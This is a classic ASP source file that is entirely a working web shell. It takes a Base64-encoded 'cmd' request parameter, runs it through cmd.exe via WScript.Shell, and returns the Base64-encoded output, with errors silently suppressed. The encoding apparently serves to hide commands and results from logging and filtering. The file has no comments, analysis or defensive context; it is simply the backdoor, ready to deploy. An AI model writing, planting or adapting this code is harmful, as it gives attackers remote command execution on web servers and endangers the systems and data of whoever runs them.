<%
On Error Resume Next
Dim cmd, result, stream, wshell, exec

cmd = Request("cmd")
If cmd <> "" Then
    cmd = Base64Decode(cmd)
    
    Set wshell = Server.CreateObject("WScript.Shell")
    Set exec = wshell.Exec("cmd.exe /c " & cmd)
    
    result = exec.StdOut.ReadAll & exec.StdErr.ReadAll
    Response.Write Base64Encode(result)
End If

Function Base64Encode(sText)
    Dim oXML, oNode
    Set oXML = CreateObject("Msxml2.DOMDocument.3.0")
    Set oNode = oXML.CreateElement("base64")
    oNode.dataType = "bin.base64"
    oNode.nodeTypedValue = Stream_StringToBinary(sText)
    Base64Encode = oNode.text
End Function

Function Base64Decode(sBase64)
    Dim oXML, oNode
    Set oXML = CreateObject("Msxml2.DOMDocument.3.0")
    Set oNode = oXML.CreateElement("base64")
    oNode.dataType = "bin.base64"
    oNode.text = sBase64
    Base64Decode = Stream_BinaryToString(oNode.nodeTypedValue)
End Function

Function Stream_StringToBinary(Text)
    Dim BinaryStream
    Set BinaryStream = CreateObject("ADODB.Stream")
    BinaryStream.Type = 2
    BinaryStream.CharSet = "utf-8"
    BinaryStream.Open
    BinaryStream.WriteText Text
    BinaryStream.Position = 0
    BinaryStream.Type = 1
    Stream_StringToBinary = BinaryStream.Read
End Function

Function Stream_BinaryToString(Binary)
    Dim BinaryStream
    Set BinaryStream = CreateObject("ADODB.Stream")
    BinaryStream.Type = 1
    BinaryStream.Open
    BinaryStream.Write Binary
    BinaryStream.Position = 0
    BinaryStream.Type = 2
    BinaryStream.CharSet = "utf-8"
    Stream_BinaryToString = BinaryStream.ReadText
End Function
%>
